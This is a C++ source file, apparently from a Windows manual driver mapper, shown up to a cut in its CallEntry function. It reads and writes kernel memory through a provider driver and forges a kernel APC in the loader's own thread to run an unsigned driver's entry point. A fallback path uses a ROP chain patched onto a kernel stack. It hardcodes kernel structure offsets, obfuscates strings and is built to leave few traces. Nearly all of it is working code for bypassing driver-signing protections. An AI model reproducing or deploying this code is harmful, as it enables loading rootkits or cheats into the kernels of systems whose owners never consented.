// ---------------------------------------------------------------------------
// mapload/mapper/runner.cpp - the entry invocation shot.
//
// Generic non-job fallback: NULL DriverObject, NULL RegistryPath. The driver
// treats that as a manual map (see Engine-ci/Driver/main.cpp).
//
// One shot only. KfCallAddr patches the parked thread's kernel stack; a retry
// after a partially applied patch could execute a truncated ROP chain. If the
// shot cannot be set up, report it; do not replay a side-effecting entry.
//
// The shipped job path is SELF: CallEntryApc inserts a manually
// built KAPC into the loader's own thread and triggers delivery with one
// NtYieldExecution syscall. No thread, event, wait object, or thread handle is
// created. KfCallAddr remains only as the generic fallback for non-job /
// canary payloads.
// ---------------------------------------------------------------------------
#include <windows.h>
#include <cstddef>
#include <cstdint>
#include <cstring>
#include <intrin.h>
#include <vector>
#include "../controller/controller.h"
#include "../controller/inhouse_ntdll.h"
#include "../controller/pure.h"
#include "../provider/provider.h"
#include "../../Common/Postbox.h"
#ifndef MAPLOAD_JOB_ONLY
#include "kforge_library.h"
#endif
#include "kforge_driver.h"
#include "runner.h"
#include "kmap.h"

namespace mapload { namespace runner {

#ifndef MAPLOAD_JOB_ONLY
static bool NtSuccess(unsigned long long status)
{
    // KfCallAddr returns the full 64-bit RAX. A 32-bit NTSTATUS error arrives
    // zero-extended, so require exact zero instead of testing the sign.
    return status == 0;
}
#endif

// ---------------------------------------------------------------------------
// Manual kernel APC inserted in the loader's own thread.
//
// The loader builds a KAPC in the config/control page, inserts it into the
// current thread's KernelMode APC list under the real KTHREAD.ThreadLock, and
// triggers delivery with one NtYieldExecution syscall. kernelRoutine runs at
// APC_LEVEL (a no-op ntoskrnl stub for driver entry, or a boot thunk for
// pool/section calls); normalRoutine, when non-zero, runs at PASSIVE_LEVEL with
// (NormalContext, SystemArgument1, SystemArgument2). No kernel thread, event,
// wait object, or thread handle is created.
// ---------------------------------------------------------------------------
namespace {

// Windows 10 19041/19045 x64 KTHREAD/ETHREAD/KPRCB offsets used by the shipped
// job target. These are the same offsets the driver's own structures use.
constexpr uint64_t kThreadLockOff = 0x40;
constexpr uint64_t kApcStateOff = 0x98;
constexpr uint64_t kSavedApcStateOff = 0x258;
constexpr uint64_t kApcStateIndexOff = 0x24A;
constexpr uint64_t kKernelApcDisableOff = 0x1E4;
constexpr uint64_t kPrcbCurrentThreadOff = 0x8;
constexpr uint32_t kMaxProcessorIndex = 0x500;   // KiProcessorBlock entries
constexpr uint32_t kThreadLookupAttempts = 8;
// ETHREAD.Cid.UniqueThread is compared with the loader TID to reject a
// PRCB.CurrentThread sample taken while another thread ran on that CPU.
constexpr uint64_t kCidThreadOff = 0x480;
constexpr uint64_t kConfigApcOff = PostboxJobApcOffset;
constexpr uint64_t kConfigStatusOff = PostboxJobStatusOffset;

struct BootstrapApc
{
    uint8_t Type;          // 0x12 (ApcObject)
    uint8_t AllFlags;
    uint8_t Size;          // 0x58
    uint8_t SpareByte1;
    uint32_t SpareLong0;
    uint64_t Thread;
    uint64_t Flink;        // ApcListEntry
    uint64_t Blink;
    uint64_t KernelRoutine;
    uint64_t RundownRoutine;
    uint64_t NormalRoutine;
    uint64_t NormalContext;
    uint64_t SystemArgument1;
    uint64_t SystemArgument2;
    uint8_t ApcStateIndex;
    uint8_t ApcMode;
    uint8_t Inserted;
    uint8_t Pad[5];
};
static_assert(sizeof(BootstrapApc) == PostboxJobApcSize, "KAPC layout changed");
static_assert(offsetof(BootstrapApc, KernelRoutine) == 0x20, "KAPC layout changed");
static_assert(offsetof(BootstrapApc, NormalRoutine) == 0x30, "KAPC layout changed");
static_assert(offsetof(BootstrapApc, NormalContext) == 0x38, "KAPC layout changed");
static_assert(offsetof(BootstrapApc, SystemArgument1) == 0x40, "KAPC layout changed");
static_assert(offsetof(BootstrapApc, SystemArgument2) == 0x48, "KAPC layout changed");
static_assert(offsetof(BootstrapApc, ApcStateIndex) == 0x50, "KAPC layout changed");
static_assert(offsetof(BootstrapApc, ApcMode) == 0x51, "KAPC layout changed");
static_assert(offsetof(BootstrapApc, Inserted) == 0x52, "KAPC layout changed");
static_assert(kConfigApcOff + sizeof(BootstrapApc) <= 0x1000,
              "KAPC does not fit the job config page");
static_assert(kConfigStatusOff + sizeof(uint32_t) <= 0x1000,
              "status word does not fit the job config page");

// MSVC has no GCC __atomic builtins. The mapped KTHREAD page is ordinary user
// memory; InterlockedExchange64 is the same lock bts/xchg the kernel uses.
static inline void PauseCpu()
{
    _mm_pause();
}

static inline uint64_t AtomicExchange64(volatile uint64_t* p, uint64_t value)
{
    return static_cast<uint64_t>(
        _InterlockedExchange64(reinterpret_cast<volatile __int64*>(p),
                               static_cast<__int64>(value)));
}

static inline void AtomicStore64(volatile uint64_t* p, uint64_t value)
{
    _InterlockedExchange64(reinterpret_cast<volatile __int64*>(p),
                           static_cast<__int64>(value));
}

static bool AcquireThreadLock(volatile uint64_t* lock)
{
    for (uint32_t i = 0; i < 0x4000000u; ++i)
    {
        if (AtomicExchange64(lock, 1) == 0) return true;
        PauseCpu();
    }
    return false;
}

bool ReadKernel64(uint64_t va, uint64_t* out)
{
    return DriverMemRead(reinterpret_cast<PVOID>(uintptr_t(va)), out, sizeof(*out)) != FALSE;
}

template <typename T>
bool ReadKernel(uint64_t va, T* out)
{
    return DriverMemRead(reinterpret_cast<PVOID>(uintptr_t(va)), out, sizeof(*out)) != FALSE;
}

bool ReadKernelBytes(uint64_t va, void* out, size_t len)
{
    return DriverMemRead(reinterpret_cast<PVOID>(uintptr_t(va)), out, len) != FALSE;
}

uint32_t g_cachedThreadTid = 0;
uint64_t g_cachedThread = 0;
uint64_t g_cachedThreadNtBase = 0;

int CompareBoundedAscii(const uint8_t* name, size_t maxLen, const char* wanted)
{
    for (size_t i = 0; i < maxLen; ++i)
    {
        const unsigned char ca = name[i];
        const unsigned char cb = static_cast<unsigned char>(wanted[i]);
        if (ca != cb) return ca < cb ? -1 : 1;
        if (!ca) return 0;
    }
    return 1;   // no NUL terminator inside the snapshot
}

// Resolve an export RVA from the live ntoskrnl image through the provider's
// kernel VA read. The whole export directory is read once per ntoskrnl base
// into a bounded snapshot through the batched VA read path, so every name,
// ordinal, and function lookup is a local memory access rather than another
// provider page read. The job path's only kernel export lookup keeps
// KernelForge and its disk-image/gadget scans off the job path.
struct ExportView
{
    uint64_t NtBase = 0;
    uint32_t NumNames = 0;
    uint32_t NumFunctions = 0;
    uint32_t AddrFuncs = 0;
    uint32_t AddrNames = 0;
    uint32_t AddrOrds = 0;
    uint32_t ExpDirRva = 0;
    uint32_t ExpDirSize = 0;
    uint64_t SizeOfImage = 0;
    bool Ready = false;
};

ExportView g_exportView;
std::vector<uint8_t> g_exportDir;
constexpr uint32_t kMaxExportDirectoryBytes = 0x40000;

bool LoadExportView(uint64_t ntBase, ExportView& view)
{
    view.Ready = false;
    g_exportDir.clear();

    IMAGE_DOS_HEADER dos{};
    if (!ReadKernel(ntBase, &dos) || dos.e_magic != IMAGE_DOS_SIGNATURE || dos.e_lfanew < 0)
        return false;

    IMAGE_NT_HEADERS64 nt{};
    if (!ReadKernel(ntBase + static_cast<uint64_t>(dos.e_lfanew), &nt) ||
        nt.Signature != IMAGE_NT_SIGNATURE ||
        nt.OptionalHeader.Magic != IMAGE_NT_OPTIONAL_HDR64_MAGIC)
        return false;

    const IMAGE_DATA_DIRECTORY& expDir =
        nt.OptionalHeader.DataDirectory[IMAGE_DIRECTORY_ENTRY_EXPORT];
    if (!expDir.VirtualAddress ||
        expDir.Size < sizeof(IMAGE_EXPORT_DIRECTORY) ||
        expDir.Size > kMaxExportDirectoryBytes)
        return false;

    g_exportDir.resize(expDir.Size);
    if (!ReadKernelBytes(ntBase + expDir.VirtualAddress, g_exportDir.data(),
                         g_exportDir.size()))
        return false;

    IMAGE_EXPORT_DIRECTORY exp{};
    std::memcpy(&exp, g_exportDir.data(), sizeof(exp));
    if (!exp.NumberOfNames || exp.NumberOfNames > 0x4000 ||
        !exp.NumberOfFunctions || exp.NumberOfFunctions > 0x10000)
        return false;

    auto InExport = [&](uint32_t rva, uint64_t bytes) -> bool
    {
        if (rva < expDir.VirtualAddress || bytes > expDir.Size) return false;
        const uint64_t off = rva - expDir.VirtualAddress;
        return off <= expDir.Size && bytes <= expDir.Size - off;
    };
    if (!InExport(exp.AddressOfFunctions,
                  static_cast<uint64_t>(exp.NumberOfFunctions) * 4) ||
        !InExport(exp.AddressOfNames,
                  static_cast<uint64_t>(exp.NumberOfNames) * 4) ||
        !InExport(exp.AddressOfNameOrdinals,
                  static_cast<uint64_t>(exp.NumberOfNames) * 2))
        return false;

    view.NtBase = ntBase;
    view.NumNames = exp.NumberOfNames;
    view.NumFunctions = exp.NumberOfFunctions;
    view.AddrFuncs = exp.AddressOfFunctions;
    view.AddrNames = exp.AddressOfNames;
    view.AddrOrds = exp.AddressOfNameOrdinals;
    view.ExpDirRva = expDir.VirtualAddress;
    view.ExpDirSize = expDir.Size;
    view.SizeOfImage = nt.OptionalHeader.SizeOfImage;
    view.Ready = true;
    return true;
}

bool ResolveKernelExport(uint64_t ntBase, const char* name, uint64_t* outVa)
{
    if (outVa) *outVa = 0;
    if (!ntBase || !name || !outVa) return false;

    if (!g_exportView.Ready || g_exportView.NtBase != ntBase)
    {
        if (!LoadExportView(ntBase, g_exportView)) return false;
    }
    const ExportView& view = g_exportView;
    if (g_exportDir.size() < sizeof(IMAGE_EXPORT_DIRECTORY)) return false;

    auto ReadDirU32 = [&](uint32_t rva) -> uint32_t
    {
        uint32_t value = 0;
        std::memcpy(&value, g_exportDir.data() + (rva - view.ExpDirRva),
                    sizeof(value));
        return value;
    };
    auto ReadDirU16 = [&](uint32_t rva) -> uint16_t
    {
        uint16_t value = 0;
        std::memcpy(&value, g_exportDir.data() + (rva - view.ExpDirRva),
                    sizeof(value));
        return value;
    };

    uint32_t lo = 0;
    uint32_t hi = view.NumNames;
    while (lo < hi)
    {
        const uint32_t mid = lo + (hi - lo) / 2;
        const uint32_t nameRva = ReadDirU32(view.AddrNames + mid * 4);
        if (nameRva < view.ExpDirRva ||
            nameRva - view.ExpDirRva >= g_exportDir.size())
            return false;
        const size_t nameOff = nameRva - view.ExpDirRva;
        const int cmp = CompareBoundedAscii(
            g_exportDir.data() + nameOff, g_exportDir.size() - nameOff, name);
        if (cmp < 0)
        {
            lo = mid + 1;
            continue;
        }
        if (cmp > 0)
        {
            hi = mid;
            continue;
        }

        const uint16_t ordinal = ReadDirU16(view.AddrOrds + mid * 2);
        if (ordinal >= view.NumFunctions) return false;
        const uint32_t funcRva = ReadDirU32(
            view.AddrFuncs + static_cast<uint32_t>(ordinal) * 4);
        if (!funcRva) return false;
        if (funcRva >= view.ExpDirRva &&
            funcRva < view.ExpDirRva + view.ExpDirSize)
            return false;

        *outVa = ntBase + funcRva;
        return true;
    }
    return false;
}

// Sample the current processor group/number. RDTSCP returns IA32_TSC_AUX in
// user mode without a syscall: the kernel programs it per processor as
// (Group << 8) | Number matching KPRCB+0xd0/+0xd1. If the KUSER_SHARED_DATA
// RDTSCP feature flag is clear or the value has unexpected bits, fall back to
// the kernel query so the result always matches the kernel's KPRCB fields.
bool SampleProcessorNumber(inh::InhProcessorNumber* Out)
{
    if (!Out) return false;
    *Out = {};
    constexpr uint64_t kUserSharedDataVa = 0x7FFE0000ull;
    constexpr uint32_t kProcessorFeaturesOff = 0x274;
    constexpr uint32_t kPfRdtscpInstructionAvailable = 32;
    const volatile uint8_t* Feature = reinterpret_cast<const volatile uint8_t*>(
        kUserSharedDataVa + kProcessorFeaturesOff + kPfRdtscpInstructionAvailable);
    if (*Feature)
    {
        unsigned int Aux = 0;
        (void)__rdtscp(&Aux);
        uint16_t Group = 0;
        uint8_t Number = 0;
        if (DecodeTscAuxProcessorNumber(Aux, &Group, &Number))
        {
            Out->Group = Group;
            Out->Number = Number;
            Out->Reserved = 0;
            return true;
        }
    }
    return inh::CurrentProcessorNumber(Out);
}

// Resolve the loader thread's KTHREAD from the current processor's PRCB.
// KiProcessorBlock is not exported, so its VA is decoded from the exported
// KeQueryPrcbAddress stub. PRCB.CurrentThread can change if the loader is
// preempted or migrated between the processor-number sample and the read, so
// a candidate is accepted only when ETHREAD.Cid.UniqueThread matches the
// loader TID; a mismatch retries the lookup and fails closed after the bound.
bool FindCurrentThread(uint64_t ntBase, uint64_t* out)
{
    *out = 0;
    const uint32_t CurrentTid = inh::CurrentThreadId();
    if (g_cachedThread && g_cachedThreadTid == CurrentTid &&
        g_cachedThreadNtBase == ntBase)
    {
        *out = g_cachedThread;
        return true;
    }

    MAPLOAD_DECODE_STR(queryPrcbName, "KeQueryPrcbAddress");
    uint64_t QueryPrcb = 0;
    if (!ResolveKernelExport(ntBase, queryPrcbName, &QueryPrcb) || !QueryPrcb)
        return false;
    constexpr uint64_t kProcessorBlockBytes =
        static_cast<uint64_t>(kMaxProcessorIndex) * 8;
    if (!g_exportView.Ready || g_exportView.NtBase != ntBase ||
        g_exportView.SizeOfImage < kProcessorBlockBytes)
        return false;
    if (QueryPrcb < ntBase ||
        QueryPrcb - ntBase > g_exportView.SizeOfImage - 14)
        return false;
    uint8_t Stub[14] = {};
    if (!ReadKernelBytes(QueryPrcb, Stub, sizeof(Stub))) return false;
    uint64_t ProcessorBlock = 0;
    if (!DecodeKiProcessorBlockVa(Stub, sizeof(Stub), QueryPrcb, ntBase,
                                  g_exportView.SizeOfImage, &ProcessorBlock) ||
        !ProcessorBlock)
        return false;
    if (ProcessorBlock - ntBase >
        g_exportView.SizeOfImage - kProcessorBlockBytes)
        return false;

    for (uint32_t attempt = 0; attempt < kThreadLookupAttempts; ++attempt)
    {
        inh::InhProcessorNumber Number{};
        if (!SampleProcessorNumber(&Number)) return false;
        if (Number.Reserved != 0 || Number.Group >= (kMaxProcessorIndex / 64) ||
            Number.Number >= 64)
            return false;
        const uint32_t Index = static_cast<uint32_t>(Number.Group) * 64u +
                               static_cast<uint32_t>(Number.Number);
        if (Index >= kMaxProcessorIndex) return false;

        uint64_t Prcb = 0;
        if (!ReadKernel64(ProcessorBlock + static_cast<uint64_t>(Index) * 8,
                          &Prcb))
            return false;
        if (Prcb < 0xFFFF800000000000ull || (Prcb & 7)) return false;

        uint64_t Thread = 0;
        if (!ReadKernel64(Prcb + kPrcbCurrentThreadOff, &Thread)) return false;
        if (!Thread || Thread < 0xFFFF800000000000ull || (Thread & 0xF))
            continue;

        uint64_t CidThread = 0;
        if (!ReadKernel64(Thread + kCidThreadOff, &CidThread)) return false;
        if (CidThread != static_cast<uint64_t>(CurrentTid)) continue;

        g_cachedThreadTid = CurrentTid;
        g_cachedThread = Thread;
        g_cachedThreadNtBase = ntBase;
        *out = Thread;
        return true;
    }
    return false;
}

} // namespace

bool ResolveNtosExport(uint64_t ntBase, const char* name, uint64_t* outVa)
{
    return ResolveKernelExport(ntBase, name, outVa);
}

bool CallEntryApc(uint64_t kernelRoutine, uint64_t normalRoutine,
                  uint64_t configVa, uint64_t ntoskrnlBase,
                  unsigned long long* entryStatus, void* userConfig,
                  const EntryApcConfig* entryConfig)
{
    if (!kernelRoutine || !configVa || !ntoskrnlBase)
    {
        LogApcEntryFailed();
        return false;
    }

    auto* provider = ProviderPick();
    if (!provider || !provider->MapUserPage || !provider->UnmapUserPage)
    {
        LogApcEntryFailed();
        return false;
    }

    uint64_t Thread = 0;
    if (!FindCurrentThread(ntoskrnlBase, &Thread))
    {
        LogApcEntryFailed();
        return false;
    }
    if (!IsKernelPointerAligned(Thread, 0x10))
    {
        LogApcEntryFailed();
        return false;
    }

    // Map the KTHREAD page(s) covering ThreadLock, ApcState and the status
    // fields once; reuse them for pre-checks and every insertion attempt.
    const uint64_t ThreadPage0Va = Thread & ~0xFFFull;
    const uint64_t ThreadPage1Va = (Thread + 0x290ull) & ~0xFFFull;
    const bool TwoThreadPages = (ThreadPage1Va != ThreadPage0Va);
    uint32_t SlotThread0 = 0, SlotThread1 = 0;
    void* ThreadPage0 = nullptr;
    void* ThreadPage1 = nullptr;
    bool ThreadPagesPaired = false;
    if (TwoThreadPages && provider->MapUserPagePair)
    {
        ThreadPagesPaired = provider->MapUserPagePair(
            ThreadPage0Va, ThreadPage1Va, &ThreadPage0, &ThreadPage1,
            &SlotThread0, &SlotThread1) != FALSE;
    }
    if (!ThreadPagesPaired)
    {
        ThreadPage0 = provider->MapUserPage(ThreadPage0Va, &SlotThread0);
        ThreadPage1 = TwoThreadPages
            ? provider->MapUserPage(ThreadPage1Va, &SlotThread1) : nullptr;
        if (!ThreadPage0 || (TwoThreadPages && !ThreadPage1))
        {
            if (ThreadPage0) provider->UnmapUserPage(SlotThread0);
            if (ThreadPage1) provider->UnmapUserPage(SlotThread1);
            LogApcEntryFailed();
            return false;
        }
    }
    struct ThreadMapGuard
    {
        IProvider* Provider;
        uint32_t Slot0;
        uint32_t Slot1;
        bool Active0;
        bool Active1;
        bool Paired;
        void Release()
        {
            if (!(Paired && Active0 && Active1 &&
                  Provider->UnmapUserPagePair &&
                  Provider->UnmapUserPagePair(Slot0, Slot1)))
            {
                if (Active0) Provider->UnmapUserPage(Slot0);
                if (Active1) Provider->UnmapUserPage(Slot1);
            }
            Active0 = false;
            Active1 = false;
            Paired = false;
        }
        ~ThreadMapGuard() { Release(); }
    } ThreadMaps{provider, SlotThread0, SlotThread1,
                 ThreadPage0 != nullptr, ThreadPage1 != nullptr,
                 ThreadPagesPaired};

    auto ThreadPtr = [&](uint64_t Offset) -> uint8_t*
    {
        const uint64_t Va = Thread + Offset;
        const uint64_t PageVa = Va & ~0xFFFull;
        void* Page = (PageVa == ThreadPage0Va) ? ThreadPage0 : ThreadPage1;
        return static_cast<uint8_t*>(Page) + (Va & 0xFFF);
    };

    int32_t ApcDisable = 0;
    std::memcpy(&ApcDisable, ThreadPtr(kKernelApcDisableOff), sizeof(ApcDisable));
    if (ApcDisable != 0)
    {
        LogApcEntryFailed();
        return false;
    }

    uint8_t ApcStateIndex = 0;
    std::memcpy(&ApcStateIndex, ThreadPtr(kApcStateIndexOff), 1);
    if (ApcStateIndex > 1)
    {
        LogApcEntryFailed();
        return false;
    }

    // Validate the lock word and kernel APC list head before writing the view
    // bootstrap or linking, so a kernel build whose layout differs at the
    // fixed offsets fails closed instead of writing through a wrong field.
    const uint64_t Head = Thread + (ApcStateIndex ? kSavedApcStateOff : kApcStateOff);
    auto* State = ThreadPtr(Head - Thread);
    auto* Lock = reinterpret_cast<volatile uint64_t*>(ThreadPtr(kThreadLockOff));
    if (!IsValidKernelLockValue(*Lock))
    {
        LogApcEntryFailed();
        return false;
    }
    bool ListValid = false;
    for (uint32_t probe = 0; probe < 3 && !ListValid; ++probe)
    {
        uint64_t Flink = 0, Blink = 0;
        std::memcpy(&Flink, State, sizeof(Flink));
        std::memcpy(&Blink, State + 8, sizeof(Blink));
        if (!IsKernelPointerAligned(Flink, 8) ||
            !IsKernelPointerAligned(Blink, 8))
            break;
        if (Flink == Head && Blink == Head)
        {
            ListValid = State[0x28] == 0 && State[0x29] == 0;
            break;
        }
        if (Flink == Head || Blink == Head) continue;
        uint64_t FlinkBlink = 0, BlinkFlink = 0;
        if (!ReadKernel64(Flink + 8, &FlinkBlink) || FlinkBlink != Head)
            continue;
        if (!ReadKernel64(Blink, &BlinkFlink) || BlinkFlink != Head)
            continue;
        ListValid = true;
    }
    if (!ListValid)
    {
        LogApcEntryFailed();
        return false;
    }

    // For the driver entry, write the 16-byte bootstrap into the view control
    // page now that slow thread discovery and checks are done, right before
    // KAPC build/link. UserBlockVa is the completed config/API block already in
    // loader memory; the normal routine copies it to its kernel stack entry
    // block and zeroes it, so no second copy is made. The view page holds no
    // derived keys, layout, target, nonce, MAC, or API table while it is armed.
    if (entryConfig)
    {
        const PostboxEntryBootstrap Bootstrap{
            entryConfig->FnCopyVirtualMemory,
            entryConfig->FnGetCurrentProcess };
        if (!PostboxEntryBootstrapValid(Bootstrap) ||
            !PostboxEntryBlockRangeValid(entryConfig->UserBlockVa,
                                         PostboxJobEntryBlockSize))
        {
            LogApcEntryFailed();
            return false;
        }
        if (!kmap::WriteView(configVa, &Bootstrap, sizeof(Bootstrap)))
        {
            LogApcEntryFailed();
            return false;
        }
    }

    // The KAPC is built directly in the mapped control page so no full KAPC
    // template (kernel pointers and thread address) sits on the loader stack.
    // List links use kernel VAs, never the temporary user alias: the alias is
    // unmapped before the wait and the dispatcher must only dereference
    // kernel memory.
    const uint64_t KacEntryKernelVa = configVa + kConfigApcOff + 0x10;
    constexpr uint64_t kWaitYieldLimit = 0x400000ull;
    constexpr uint64_t kUnlinkRetryInterval = 0x10000ull;
    static_assert((kUnlinkRetryInterval & (kUnlinkRetryInterval - 1)) == 0,
                  "unlink retry interval must be a power of two");

    bool Inserted = false;
    for (uint32_t attempt = 0; attempt < 8 && !Inserted; ++attempt)
    {
        // KTHREAD mappings are already held. Map the config page only for
        // this insertion attempt unless the caller supplied its own alias.
        uint32_t SlotCfg = 0;
        void* CfgPage = userConfig
            ? userConfig : provider->MapUserPage(configVa & ~0xFFFull, &SlotCfg);
        if (!CfgPage) continue;

        auto* Cfg = reinterpret_cast<uint8_t*>(CfgPage) + (configVa & 0xFFF);

        auto* ApcMem = reinterpret_cast<BootstrapApc*>(Cfg + kConfigApcOff);
        std::memset(ApcMem, 0, sizeof(*ApcMem));
        ApcMem->Type = 0x12;                 // ApcObject
        ApcMem->Size = sizeof(BootstrapApc); // 0x58
        ApcMem->Thread = Thread;
        ApcMem->KernelRoutine = kernelRoutine;
        ApcMem->NormalRoutine = normalRoutine;
        if (entryConfig)
        {
            ApcMem->NormalContext = configVa;
            ApcMem->SystemArgument1 = entryConfig->UserBlockVa;
        }
        else
        {
            ApcMem->NormalContext = 0;
            ApcMem->SystemArgument1 = configVa;
        }
        ApcMem->SystemArgument2 = configVa + kConfigStatusOff;
        ApcMem->ApcStateIndex = ApcStateIndex;
        ApcMem->ApcMode = 0;                 // KernelMode
        ApcMem->Inserted = 0;
        *reinterpret_cast<uint32_t*>(Cfg + kConfigStatusOff) = 0xFFFFFFFFu;

        uint64_t Blink = *reinterpret_cast<uint64_t*>(State + 8);
        uint32_t SlotBlink = 0;
        void* BlinkPage = nullptr;
        uint8_t* BlinkUser = State;    // empty list: Blink == Head
        bool blinkMapped = false;
        bool blinkFail = false;
        if (Blink != Head)
        {
            if ((Blink & ~0xFFFull) == (Head & ~0xFFFull))
            {
                BlinkUser = ThreadPtr(Blink - Thread);
            }
            else
            {
                BlinkPage = provider->MapUserPage(Blink & ~0xFFFull, &SlotBlink);
                if (!BlinkPage)
                {
                    blinkFail = true;
                }
                else
                {
                    BlinkUser = reinterpret_cast<uint8_t*>(BlinkPage) + (Blink & 0xFFF);
                    blinkMapped = true;
                }
            }
        }
        if (blinkFail)
        {
            if (!userConfig) provider->UnmapUserPage(SlotCfg);
            continue;
        }

        bool linked = false;
        if (AcquireThreadLock(Lock))
        {
            if (*reinterpret_cast<uint64_t*>(State + 8) == Blink)
            {
                auto* Entry = reinterpret_cast<uint64_t*>(Cfg + kConfigApcOff + 0x10);
                Entry[0] = Head;
                Entry[1] = Blink;
                *reinterpret_cast<uint64_t*>(BlinkUser) = KacEntryKernelVa;
                *reinterpret_cast<uint64_t*>(State + 8) = KacEntryKernelVa;
                State[0x29] = 1;               // KAPC_STATE.KernelApcPending
                ApcMem->Inserted = 1;
                linked = true;
                Inserted = true;
            }
            AtomicStore64(Lock, 0);
        }
        if (blinkMapped) provider->UnmapUserPage(SlotBlink);
        if (!userConfig) provider->UnmapUserPage(SlotCfg);
        if (!linked) continue;
    }

    if (!Inserted)
    {
        LogApcEntryFailed();
        return false;
    }

    ThreadMaps.Release();

    // The KAPC is linked by kernel VAs and the temporary user alias has been
    // released (or is caller-owned through userConfig). Poll status through a
    // short-lived mapping per yield, never a persistent alias.
    auto ReadStatusWord = [&](uint32_t* OutStatus) -> bool
    {
        if (!OutStatus) return false;
        if (userConfig)
        {
            auto* Cfg = reinterpret_cast<uint8_t*>(userConfig) + (configVa & 0xFFF);
            *OutStatus = *reinterpret_cast<volatile uint32_t*>(Cfg + kConfigStatusOff);
            return true;
        }
        uint32_t SlotCfg = 0;
        void* CfgPage = provider->MapUserPage(configVa & ~0xFFFull, &SlotCfg);
        if (!CfgPage) return false;
        auto* Cfg = reinterpret_cast<uint8_t*>(CfgPage) + (configVa & 0xFFF);
        *OutStatus = *reinterpret_cast<volatile uint32_t*>(Cfg + kConfigStatusOff);
        provider->UnmapUserPage(SlotCfg);
        return true;
    };

    // Trigger APC delivery. Any syscall returns through KiSystemServiceExit,
    // which drains KernelApcPending before returning to user mode. On timeout,
    // unlink the still-queued KAPC under the real thread lock so the caller
    // can free the config/image without leaving a dangling APC pointer.
    for (uint64_t i = 0;; ++i)
    {
        inh::YieldExecution();
        uint32_t Status = 0xFFFFFFFFu;
        const bool StatusRead = ReadStatusWord(&Status);
        if (StatusRead && Status != 0xFFFFFFFFu)
        {
            if (entryStatus) *entryStatus = Status;
            if (Status == 0)
            {
                MAPLOAD_LOGF("[+] APC entry: driver entry returned success");
                return true;
            }
            MAPLOAD_LOGF("[-] APC entry: driver entry returned failure (0x%08X)", Status);
            return false;
        }

        // Once the yield limit is reached, retry the unlink periodically
        // instead of only once. If the KAPC was concurrently dequeued for
        // delivery, the link check fails and subsequent yields let the normal
        // routine publish status. If it is still queued, a later attempt can
        // remove it after a transient mapping/lock failure. Never return while
        // the KAPC may still be queued: the caller frees config/image on false.
        if (i >= kWaitYieldLimit &&
            ((i - kWaitYieldLimit) & (kUnlinkRetryInterval - 1)) == 0)
        {
            bool Removed = false;
            const uint64_t LockVa = Thread + kThreadLockOff;
            const uint64_t LockPageVa = LockVa & ~0xFFFull;
            const uint64_t StatePageVa = Head & ~0xFFFull;
            const bool SharedLockState = (LockPageVa == StatePageVa);
            uint32_t SlotL = 0, SlotS = 0;
            void* LockPage = provider->MapUserPage(LockPageVa, &SlotL);
            void* StatePage = SharedLockState
                ? LockPage : provider->MapUserPage(StatePageVa, &SlotS);
            if (SharedLockState) SlotS = SlotL;
            if (LockPage && StatePage)
            {
                auto* StateBase = reinterpret_cast<uint8_t*>(StatePage);
                auto* State = StateBase + (Head & 0xFFF);
                auto* Lock = reinterpret_cast<volatile uint64_t*>(
                    reinterpret_cast<uint8_t*>(LockPage) + (LockVa & 0xFFF));
                uint32_t SlotCfg = 0;
                void* CfgPage = userConfig
                    ? userConfig : provider->MapUserPage(configVa & ~0xFFFull, &SlotCfg);
                if (CfgPage)
                {
                    auto* Cfg = reinterpret_cast<uint8_t*>(CfgPage) + (configVa & 0xFFF);
                    auto* KacEntry = reinterpret_cast<uint64_t*>(Cfg + kConfigApcOff + 0x10);
                    auto* ApcMem = reinterpret_cast<BootstrapApc*>(Cfg + kConfigApcOff);
                    const uint64_t Prev = KacEntry[1];
                    const uint64_t Next = KacEntry[0];
                    if (Prev >= 0xFFFF800000000000ull &&
                        Next >= 0xFFFF800000000000ull &&
                        Prev != KacEntryKernelVa && Next != KacEntryKernelVa)
                    {
                        uint32_t SlotP = 0, SlotN = 0;
                        void* PrevPage = nullptr;
                        void* NextPage = nullptr;
                        uint8_t* PrevPtr = nullptr;
                        uint8_t* NextPtr = nullptr;
                        if ((Prev & ~0xFFFull) == StatePageVa)
                            PrevPtr = StateBase + (Prev & 0xFFF);
                        else
                        {
                            PrevPage = provider->MapUserPage(Prev & ~0xFFFull, &SlotP);
                            if (PrevPage)
                                PrevPtr = reinterpret_cast<uint8_t*>(PrevPage) + (Prev & 0xFFF);
                        }
                        if ((Next & ~0xFFFull) == StatePageVa)
                            NextPtr = StateBase + (Next & 0xFFF);
                        else
                        {
                            NextPage = provider->MapUserPage(Next & ~0xFFFull, &SlotN);
                            if (NextPage)
                                NextPtr = reinterpret_cast<uint8_t*>(NextPage) + (Next & 0xFFF);
                        }
                        if (PrevPtr && NextPtr && AcquireThreadLock(Lock))
                        {
                            if (ApcMem->Inserted != 0 && KacEntry[0] == Next &&
                                KacEntry[1] == Prev)
                            {
                                *reinterpret_cast<volatile uint64_t*>(PrevPtr) = Next;
                                *reinterpret_cast<volatile uint64_t*>(NextPtr + 8) = Prev;
                                ApcMem->Inserted = 0;
                                const uint64_t Hf =
                                    *reinterpret_cast<volatile uint64_t*>(State);
                                const uint64_t Hb =
                                    *reinterpret_cast<volatile uint64_t*>(State + 8);
                                if (Hf == Head && Hb == Head) State[0x29] = 0;
                                Removed = true;
                            }
                            AtomicStore64(Lock, 0);
                        }
                        if (PrevPage) provider->UnmapUserPage(SlotP);
                        if (NextPage) provider->UnmapUserPage(SlotN);
                    }
                    if (!userConfig) provider->UnmapUserPage(SlotCfg);
                }
            }
            if (LockPage) provider->UnmapUserPage(SlotL);
            if (!SharedLockState && StatePage) provider->UnmapUserPage(SlotS);
            if (Removed)
            {
                if (entryStatus) *entryStatus = 0xC0000001u;
                MAPLOAD_LOGF("[-] APC entry: timeout; queued APC removed");
                return false;
            }
        }
    }
}

#ifndef MAPLOAD_JOB_ONLY
bool CallEntry(uint64_t imageBase, uint64_t entryRva, uint64_t arg2,
               unsigned long long* entryStatus)
{
    void* entry = reinterpret_cast<void*>(imageBase + entryRva);
    void* args[] = { nullptr, reinterpret_cast<void*>(uintptr_t(arg2)) };

    unsigned long long status = 0xC0000001ULL;   // STATUS_UNSUCCESSFUL sentinel

    if (!KfCallAddr(entry, args, 2, reinterpret_cast<void**>(&status)))
    {
        MAPLOAD_LOGF("[-] KfCallAddr(entry) failed before the ROP shot completed");
        if (entryStatus) *entryStatus = status;
        return false;
    }

    if (entryStatus) *entryStatus = status;

    if (NtSuccess(status))
    {
        MAPLOAD_LOGF("[+] driver entry returned success (status 0x%08llX)",
            (unsigned long long)status);
        return true;
    }

